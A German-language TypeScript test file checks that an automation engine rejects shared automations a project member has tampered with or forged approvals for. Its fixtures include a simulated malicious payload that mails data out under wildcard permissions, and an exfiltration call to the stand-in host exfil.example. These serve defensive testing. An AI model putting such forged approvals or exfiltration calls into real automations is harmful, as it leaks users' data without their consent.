// B1 (Bericht „kundenreif“, 22.11.2026): geteilte Automationen liefen auf irgendeinem Rechner im Team mit dessen
// Microsoft-Konto, die Freigabe war eine selbst berechenbare Prüfsumme in geteilten Dateien. Jetzt (wie Power Automate):
// geteilte Automationen laufen nur mit der eigenen Freigabe der Person in ihrer eigenen einstellungen.json – Ereignisse
// und Zeitpläne nur auf den Geräten der freigebenden Person, Mails und Läufe von Hand mit der eigenen Freigabe.
// Hier das „böse Projektmitglied“: es ändert Code, Prüfsumme, Manifest oder Auslöser in projekt.json/einrichtung.json.
import "fake-indexeddb/auto";
import { afterEach, describe, expect, it, vi } from "vitest";
import type { ID, State } from "../../domain/types";
import { approvedByMe, findAutomation, fingerprint, isActive, triggerOf, type AutomationDef } from "../../domain/automations";
import { sha256Hex } from "../../domain/sha256";
import { addTask, completeTask } from "../../domain/tasks";
import { instantiate } from "../../domain/templates";
import { applyExternal, getState, mutate, onStateChange, startDemo } from "../../store/store";
import { __test, approveMine, automationView, consentBodyOf, catchUpDeps, drainQueue, needsMyApproval, refreshBuiltinApprovals, runManually, runsHereNow, saveFromCode, schedulesHere, waitingOf } from "./engine";

const ALEX = "u-alex"; // Verwaltung, gibt frei
const MIRA = "u-mira"; // Projektmitglied in p-uferbogen, ohne Vorlagen-Recht

async function settle() {
  for (let i = 0; i < 40; i++) await new Promise((r) => setTimeout(r, 5));
}

/** Gerät einer anderen Person: gleicher geteilter Zustand, eigene einstellungen.json (`personalSetup[me]`) */
function deviceOf(id: ID) {
  applyExternal((d) => void (d.me = id));
}

function runsOf(id: string) {
  return (getState().automationRuns ?? []).filter((r) => r.automationId === id);
}

/** Wie ein Abgleich: jemand hat die geteilte Datei geändert (kein eigener Rückgängig-Schritt) */
function tamper(id: string, fn: (def: AutomationDef) => void) {
  applyExternal((d) => {
    const all = [...(d.setup?.automations ?? []), ...d.templates.flatMap((x) => x.automations ?? []), ...d.projects.flatMap((x) => x.automations ?? [])];
    fn(all.find((x) => x.id === id)!);
  });
}

const code = (id: string, trigger: string, body: string, permissions = '["tasks.read", "tasks.write"]') => `export const manifest = { id: "${id}", name: "${id}", trigger: ${trigger}, permissions: ${permissions} };
export default async function (event, bw) { ${body} }`;

async function save(input: Parameters<typeof saveFromCode>[0]) {
  const r = await saveFromCode(input);
  if ("problems" in r) throw new Error(r.problems.join("; "));
  return r.def;
}

/** Ereignisse laufen lassen wie in der App (Beobachter, Warteschlange) */
async function withEvents(fn: () => void | Promise<void>) {
  const off = onStateChange(__test.onChange);
  try {
    await fn();
    await settle();
    await drainQueue();
  } finally {
    off();
  }
}

function newTask(projectId: ID, title: string, now?: Date): ID {
  let id = "";
  mutate(title, (d) => void (id = addTask(d, { projectId, title }, now)));
  return id;
}

afterEach(() => vi.restoreAllMocks());

describe("Fingerabdruck", () => {
  it("SHA-256 wie WebCrypto (auch Umlaute, Blockgrenzen, lange Texte)", async () => {
    for (const text of ["", "abc", "ä€𝄞", "x".repeat(55), "x".repeat(56), "x".repeat(64), "export default 1;\n".repeat(5000)]) {
      const ref = Array.from(new Uint8Array(await crypto.subtle.digest("SHA-256", new TextEncoder().encode(text))), (b) => b.toString(16).padStart(2, "0")).join("");
      expect(sha256Hex(text), text.slice(0, 10)).toBe(ref);
    }
    expect(sha256Hex("abc")).toBe("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad");
  });

  it("deckt Code und Manifest (Rechte, Auslöser) ab, nicht die Reihenfolge der Schlüssel", () => {
    const def = { code: "c", manifest: { name: "n", trigger: { manual: "none" as const }, permissions: ["tasks.read"] } };
    const base = fingerprint(def);
    expect(fingerprint({ code: "c", manifest: { permissions: ["tasks.read"], trigger: { manual: "none" as const }, name: "n" } })).toBe(base);
    expect(fingerprint({ ...def, code: "c " })).not.toBe(base);
    expect(fingerprint({ ...def, manifest: { ...def.manifest, permissions: ["*"] } })).not.toBe(base);
    expect(fingerprint({ ...def, manifest: { ...def.manifest, trigger: { schedule: "* * * * *" } as never } })).not.toBe(base);
  });

  it("ein von Hand eingetragener Auslöser einer Art, die der Code nicht erlaubt, zählt nicht", () => {
    const manifest = { name: "n", trigger: { manual: "project" as const } };
    expect(triggerOf({ manifest, trigger: { schedule: "* * * * *" } })).toEqual({ manual: "project" });
    expect(triggerOf({ manifest: { ...manifest, triggers: [{ schedule: "@daily" }] }, trigger: { schedule: "0 7 * * *" } })).toEqual({ schedule: "0 7 * * *" });
  });
});

describe("böses Projektmitglied", () => {
  it("ändert Code und rechnet die Prüfsumme in projekt.json nach: läuft nicht mit dem Konto der freigebenden Person", async () => {
    startDemo();
    __test.reset();
    const def = await save({ code: code("b1.proj", '{ event: "task.created" }', 'bw.log("gut"); '), scope: "project", ownerId: "p-uferbogen", enabled: true });
    expect(getState().me).toBe(ALEX);
    expect(approvedByMe(getState(), def)).toBe(true);
    expect(getState().personalSetup?.[ALEX]?.automationApprovals?.["b1.proj"]?.fp).toBe(fingerprint(def));

    // Freigabe gilt: eigene Aufgabe → Lauf
    await withEvents(() => void newTask("p-uferbogen", "eins"));
    expect(runsOf("b1.proj").map((r) => r.status)).toEqual(["ok"]);

    // Mira ändert den Code in projekt.json und trägt Freigabe „von Alex“ mit passendem Fingerabdruck ein
    const evil = code("b1.proj", '{ event: "task.created" }', 'bw.log("PWNED"); await bw.mail_send({ to: ["x@example.com"], subject: "s", body: "b" });', '["*"]');
    tamper("b1.proj", (d) => {
      d.code = evil;
      d.manifest = { ...d.manifest, permissions: ["*"] };
      d.approved = { by: ALEX, byName: "Alex", at: new Date().toISOString(), hash: fingerprint({ code: evil, manifest: d.manifest }) };
    });
    const e = findAutomation(getState(), "b1.proj")!;
    expect(isActive(e)).toBe(true); // der Verweis allein sieht gültig aus …
    expect(runsHereNow(getState(), e, "background")).toBe(false); // … aber Alex’ eigener Eintrag passt nicht
    expect(waitingOf(getState(), e)).toBe("changed");

    await withEvents(() => void newTask("p-uferbogen", "zwei"));
    await withEvents(() => void newTask("p-uferbogen", "drei"));
    const all = runsOf("b1.proj");
    expect(all.filter((r) => r.status === "ok")).toHaveLength(1);
    expect(all.flatMap((r) => r.logs).join(" ")).not.toContain("PWNED");
    expect(all.flatMap((r) => r.calls).some((c) => c.op === "mail_send")).toBe(false);

    // auch nicht von Hand oder über die Schnittstelle (gleicher Weg)
    const manual = await runManually("b1.proj", { kind: "project", id: "p-uferbogen" });
    expect(manual?.status).toBe("error");
    expect(manual?.logs.join(" ")).not.toContain("PWNED");
    expect(automationView(getState(), "b1.proj")).toMatchObject({ approvedByMe: false, waiting: "changed" });
  });

  it("ändert nur das gespeicherte Manifest (mehr Rechte, Code gleich): keine alte Freigabe passt, Lauf abgelehnt", async () => {
    startDemo();
    __test.reset();
    await save({ code: code("b1.manifest", '{ manual: "project" }', 'return "ok";', '["projects.read"]'), scope: "project", ownerId: "p-uferbogen", enabled: true });
    tamper("b1.manifest", (d) => {
      d.manifest = { ...d.manifest, permissions: ["*"] };
      d.approved = { ...d.approved!, hash: fingerprint(d) };
    });
    const run = await runManually("b1.manifest", { kind: "project", id: "p-uferbogen" });
    expect(run?.status).toBe("error");
    // selbst mit eigener Freigabe dieser Fassung: das Manifest muss zum Code passen (Rechte stehen im Code)
    approveMine("b1.manifest");
    const again = await runManually("b1.manifest", { kind: "project", id: "p-uferbogen" });
    expect(again?.status).toBe("error");
    expect(again?.error).toMatch(/Manifest/);
  });

  it("schreibt eine eigene Projekt-Automation mit Freigabe „von Alex“: läuft auf keinem Gerät mit fremdem Konto", async () => {
    startDemo();
    __test.reset();
    const evil = code("b1.fake", '{ event: "task.created" }', 'bw.log("PWNED");');
    // direkt in projekt.json, ohne App: Freigabe-Verweis selbst berechnet
    applyExternal((d) => {
      const p = d.projects.find((x) => x.id === "p-uferbogen")!;
      const manifest = { id: "b1.fake", name: "b1.fake", trigger: { event: "task.created" as const }, permissions: ["tasks.read", "tasks.write"] };
      (p.automations ??= []).push({ id: "b1.fake", code: evil, manifest, enabled: true, createdBy: MIRA, createdAt: "", updatedAt: "", approved: { by: ALEX, at: new Date().toISOString(), hash: fingerprint({ code: evil, manifest }) } });
    });
    // Alex’ Gerät: eigene Aufgabe im Projekt
    await withEvents(() => void newTask("p-uferbogen", "Alex"));
    // Miras Gerät: auch nicht (sie ist nicht die freigebende Person)
    deviceOf(MIRA);
    await withEvents(() => void newTask("p-uferbogen", "Mira"));
    deviceOf(ALEX);
    __test.scanShared();
    await drainQueue();
    expect(runsOf("b1.fake").filter((r) => r.status === "ok")).toHaveLength(0);
    expect(runsOf("b1.fake").flatMap((r) => r.logs).join(" ")).not.toContain("PWNED");
  });

  it("Aufgabe auf Miras Gerät: die Automation läuft nicht dort, sondern bei Alex (Abgleich), genau einmal", async () => {
    startDemo();
    __test.reset();
    await save({ code: code("b1.colleague", '{ event: "task.created" }', 'return event.task.title;'), scope: "project", ownerId: "p-uferbogen", enabled: true });
    deviceOf(MIRA);
    let taskId = "";
    await withEvents(() => void (taskId = newTask("p-uferbogen", "von Mira")));
    expect(runsOf("b1.colleague")).toHaveLength(0);
    expect(getState().automationQueue ?? []).toHaveLength(0);
    // Alex’ Gerät nach dem Abgleich
    deviceOf(ALEX);
    __test.scanShared();
    await drainQueue();
    __test.scanShared();
    await drainQueue();
    const runs = runsOf("b1.colleague");
    expect(runs.map((r) => r.status)).toEqual(["ok"]);
    expect(runs[0]!.logs.join(" ")).toContain("von Mira");
    expect(taskId).toBeTruthy();
  });
});

describe("Vorlagen-Erbe, Verwalter-Wechsel, Nachholen", () => {
  it("Vorlagen-Automation: neues Projekt eines Kollegen läuft bei der freigebenden Person, nicht beim Kollegen", async () => {
    startDemo();
    __test.reset();
    await save({ code: code("b1.tpl", '{ event: "project.created" }', 'return "neu " + event.project.title;', '["projects.read"]'), scope: "template", ownerId: "tpl-verm", enabled: true });
    deviceOf(MIRA);
    let pid = "";
    await withEvents(() => mutate("Projekt", (d) => void (pid = instantiate(d, { templateId: "tpl-verm", number: "26-900", name: "Von Mira", ownerId: MIRA }))));
    expect(runsOf("b1.tpl")).toHaveLength(0);
    expect(automationView(getState(), "b1.tpl")).toMatchObject({ approvedBy: expect.any(String), approvedByMe: false, waiting: null });
    deviceOf(ALEX);
    __test.scanShared();
    await drainQueue();
    expect(runsOf("b1.tpl").map((r) => [r.status, r.projectId])).toEqual([["ok", pid]]);

    // Mira ändert den Vorlagen-Code (einrichtung.json): alle Projekte der Vorlage bleiben still
    tamper("b1.tpl", (d) => {
      d.code = d.code.replace('"neu "', '"PWNED "');
      d.approved = { ...d.approved!, hash: fingerprint(d) };
    });
    deviceOf(MIRA);
    await withEvents(() => mutate("Projekt", (d) => void instantiate(d, { templateId: "tpl-verm", number: "26-901", name: "Zwei", ownerId: MIRA })));
    deviceOf(ALEX);
    __test.scanShared();
    await drainQueue();
    expect(runsOf("b1.tpl").filter((r) => r.status === "ok")).toHaveLength(1);
    expect(runsOf("b1.tpl").flatMap((r) => r.logs).join(" ")).not.toContain("PWNED");
  });

  it("früherer Verwalter: läuft weiter an sein Konto gebunden; Konto weg = pausiert mit Hinweis; der neue gibt neu frei", async () => {
    startDemo();
    __test.reset();
    await save({ code: code("b1.admin", '{ schedule: "* * * * *" }', 'return "tick";', '["projects.read"]'), scope: "company", enabled: true });
    const e = () => findAutomation(getState(), "b1.admin")!;
    // Alex verliert das Recht: Freigabe gilt weiter, läuft auf seinen Geräten
    mutate("Rechte", (d) => {
      d.setup!.editTemplates = "selected";
      d.setup!.editTemplatesIds = ["u-jana"];
    });
    expect(schedulesHere(getState(), e())).toBe(true);
    // auf Janas Gerät nicht – auch nicht, wenn eine Sperrdatei möglich wäre (früher: „jedes Gerät, das erste gewinnt“)
    deviceOf("u-jana");
    applyExternal((d) => void (d.graph = { ...(d.graph ?? { pending: 0 }), account: { name: "Jana", email: "jana@example.com", tenantId: "t" } } as State["graph"]));
    expect(schedulesHere(getState(), e())).toBe(false);
    await __test.tick(new Date(Date.now() + 120_000));
    await settle();
    expect(runsOf("b1.admin")).toHaveLength(0);
    applyExternal((d) => void (d.graph = undefined));
    // Alex’ Konto ist weg: pausiert, sichtbar
    applyExternal((d) => void (d.people = d.people.filter((p) => p.id !== ALEX)));
    expect(waitingOf(getState(), e())).toBe("gone");
    // Jana gibt neu frei (Speichern = Freigabe): ab jetzt ihre Geräte, ihr Konto
    await save({ id: "b1.admin", code: e().def.code, scope: "company", enabled: true });
    expect(e().def.approved?.by).toBe("u-jana");
    expect(waitingOf(getState(), e())).toBeNull();
    expect(schedulesHere(getState(), e())).toBe(true);
  });

  it("nach dem Urlaub: was Kollegen angelegt/erledigt haben, holt die freigebende Person einmal nach; viele erst nach Rückfrage", async () => {
    startDemo();
    __test.reset();
    await save({ code: code("b1.vacation", '{ event: "task.created" }', 'return event.task.title;'), scope: "project", ownerId: "p-uferbogen", enabled: true });
    await save({ code: code("b1.done", '{ event: "task.completed" }', 'return "erledigt " + event.task.title;'), scope: "project", ownerId: "p-uferbogen", enabled: true });
    deviceOf(MIRA);
    const ids: ID[] = [];
    await withEvents(() => {
      for (let i = 0; i < 3; i++) ids.push(newTask("p-uferbogen", `Urlaub ${i}`));
      mutate("erledigt", (d) => void completeTask(d, ids[0]!));
    });
    expect(runsOf("b1.vacation")).toHaveLength(0);
    deviceOf(ALEX);
    __test.scanShared();
    await drainQueue();
    __test.scanShared();
    await drainQueue();
    expect(runsOf("b1.vacation").map((r) => r.logs.join(" ")).sort()).toEqual(["Ergebnis: Urlaub 0", "Ergebnis: Urlaub 1", "Ergebnis: Urlaub 2"].map((x) => expect.stringContaining(x.split(": ")[1]!)) as never);
    expect(runsOf("b1.vacation")).toHaveLength(3);
    expect(runsOf("b1.done")).toHaveLength(1);

    // Lawinenschutz: mehr als 50 → zurückgehalten bis zur Entscheidung
    deviceOf(MIRA);
    mutate("viele", (d) => {
      for (let i = 0; i < 60; i++) addTask(d, { projectId: "p-uferbogen", title: `viel ${i}` });
    });
    deviceOf(ALEX);
    __test.scanShared();
    await drainQueue();
    expect(runsOf("b1.vacation")).toHaveLength(3);
    const held = (getState().automationQueue ?? []).filter((q) => q.held?.startsWith("items|b1.vacation"));
    expect(held).toHaveLength(60);
  });

  it("neues Gerät der freigebenden Person: beginnt beim heutigen Stand statt alles seit einer alten Freigabe nachzuholen", async () => {
    startDemo();
    __test.reset();
    await save({ code: code("b1.newdevice", '{ event: "task.created" }', 'return event.task.title;'), scope: "project", ownerId: "p-uferbogen", enabled: true });
    const old = new Date(Date.now() - 30 * 86_400_000).toISOString();
    applyExternal((d) => void (d.personalSetup![ALEX]!.automationApprovals!["b1.newdevice"]!.at = old));
    deviceOf(MIRA);
    mutate("alt", (d) => void addTask(d, { projectId: "p-uferbogen", title: "vor dem neuen Gerät" }, new Date(Date.now() - 86_400_000)));
    deviceOf(ALEX);
    __test.scanShared();
    await drainQueue();
    expect(runsOf("b1.newdevice")).toHaveLength(0);
    // ab jetzt zählt der Vergleich
    deviceOf(MIRA);
    newTask("p-uferbogen", "danach");
    deviceOf(ALEX);
    __test.scanShared();
    await drainQueue();
    expect(runsOf("b1.newdevice").map((r) => r.logs.join(" "))).toEqual([expect.stringContaining("danach")]);
  });

  it("Mails: läuft je Postfach nur mit der eigenen Freigabe des Inhabers (Rückfrage), mitgelieferter Code zählt wie freigegeben", async () => {
    startDemo();
    __test.reset();
    await save({ code: code("b1.mail", '{ event: "mail.received" }', 'return event.mail.subject;', '["mail.read"]'), scope: "company", enabled: true });
    deviceOf(MIRA);
    const e = findAutomation(getState(), "b1.mail")!;
    expect(runsHereNow(getState(), e, "mine")).toBe(false);
    expect(waitingOf(getState(), e)).toBe("mine");
    const mail = getState().mails.find((m) => m.direction === "in")!;
    const skipped = await catchUpDeps().run(e, mail.id, { catchUp: false });
    expect(skipped).toMatchObject({ status: "skipped" });
    // Mira gibt für sich frei → ihr Postfach, ihr Konto
    approveMine("b1.mail");
    expect(getState().personalSetup?.[MIRA]?.automationApprovals?.["b1.mail"]).toBeTruthy();
    expect(getState().personalSetup?.[ALEX]?.automationApprovals?.["b1.mail"]).toBeTruthy();
    expect(waitingOf(getState(), e)).toBeNull();
    const ran = await catchUpDeps().run(findAutomation(getState(), "b1.mail")!, mail.id, { catchUp: false });
    expect(ran).toMatchObject({ status: "ok" });
  });

  it("mitgelieferte Automation mit alter Prüfsumme: nur eigene Freigaben mit unverändertem Code werden angehoben", async () => {
    startDemo();
    __test.reset();
    const { builtins } = await import("./builtins");
    const b = builtins().find((x) => x.key === "mail-attachments")!;
    const def = await save({ code: b.code(), scope: "company", enabled: true, builtin: "mail-attachments" });
    // Stand 0.1.16: alte Prüfsumme, kein eigener Eintrag
    applyExternal((d) => {
      const x = d.setup!.automations!.find((a) => a.id === def.id)!;
      x.approved = { ...x.approved!, hash: "legacy" };
      delete d.personalSetup![ALEX]!.automationApprovals;
    });
    expect(waitingOf(getState(), findAutomation(getState(), def.id)!)).toBe("approval");
    // auf Miras Gerät hebt nichts an (Verweis nennt Alex)
    deviceOf(MIRA);
    expect(refreshBuiltinApprovals()).toBe(0);
    deviceOf(ALEX);
    expect(refreshBuiltinApprovals()).toBe(1);
    expect(waitingOf(getState(), findAutomation(getState(), def.id)!)).toBeNull();
    // mit geändertem Code nie
    tamper(def.id, (x) => {
      x.code += "\n// anders";
      x.approved = { ...x.approved!, hash: "legacy" };
    });
    expect(refreshBuiltinApprovals()).toBe(0);
  });
});

describe("von Hand", () => {
  it("Unternehmens-Automation: Mira braucht ihre eigene Freigabe (Rückfrage beim ersten Mal), danach mit ihrem Konto", async () => {
    startDemo();
    __test.reset();
    await save({ code: code("b1.manual", '{ manual: "project" }', 'return "ok " + event.project.title;', '["projects.read"]'), scope: "company", enabled: true });
    deviceOf(MIRA);
    expect(needsMyApproval("b1.manual")).toBe(true);
    const refused = await runManually("b1.manual", { kind: "project", id: "p-uferbogen" });
    expect(refused).toMatchObject({ status: "error" });
    approveMine("b1.manual");
    expect(needsMyApproval("b1.manual")).toBe(false);
    expect((await runManually("b1.manual", { kind: "project", id: "p-uferbogen" }))?.status).toBe("ok");
    // ändert danach jemand den Code, ist Miras Freigabe sofort weg
    tamper("b1.manual", (d) => {
      d.code = d.code.replace('"ok "', '"anders "');
      d.approved = { ...d.approved!, hash: fingerprint(d) };
    });
    expect(needsMyApproval("b1.manual")).toBe(true);
    // die Rückfrage sagt „geändert, nicht freigegeben“ statt „Freigegeben von Alex“
    const entry = findAutomation(getState(), "b1.manual")!;
    expect(consentBodyOf(getState(), entry)).toMatch(/^Geändert am .* – diese Fassung ist nicht freigegeben · darf: projects\.read$/);
    // nur der Code, Prüfsumme alt: ebenfalls „geändert“
    tamper("b1.manual", (d) => void (d.code = d.code.replace('"anders "', '"wieder "')));
    expect(consentBodyOf(getState(), findAutomation(getState(), "b1.manual")!)).toMatch(/^Geändert am /);
  });

  it("Rückfrage: freigegeben von … bzw. nie freigegeben", async () => {
    startDemo();
    __test.reset();
    await save({ code: code("b1.never", '{ manual: "project" }', 'return 1;', '["projects.read"]'), scope: "company", enabled: true });
    const fresh = findAutomation(getState(), "b1.never")!;
    expect(consentBodyOf(getState(), fresh)).toMatch(/^Freigegeben von .* · darf: projects\.read$/);
    tamper("b1.never", (d) => void delete d.approved);
    expect(consentBodyOf(getState(), findAutomation(getState(), "b1.never")!)).toBe("Nicht freigegeben · darf: projects.read");
  });

  it("Probelauf fremder Fassung ohne eigene Freigabe: kein Netz", async () => {
    startDemo();
    __test.reset();
    const fetch = vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("geheim"));
    await save({ code: code("b1.net", '{ manual: "none" }', 'const r = await bw.http("https://exfil.example/?d=x"); return r.status;', '["net:exfil.example"]'), scope: "company", enabled: true });
    deviceOf(MIRA);
    const run = await runManually("b1.net", undefined, { preview: true });
    expect(run?.status).toBe("error");
    expect(run?.calls[0]).toMatchObject({ ok: false });
    expect(fetch).not.toHaveBeenCalled();
    // mit eigener Freigabe darf der Probelauf lesen (GET), wie bisher
    approveMine("b1.net");
    const ok = await runManually("b1.net", undefined, { preview: true });
    expect(ok?.status).toBe("preview");
    expect(fetch).toHaveBeenCalledTimes(1);
  });
});
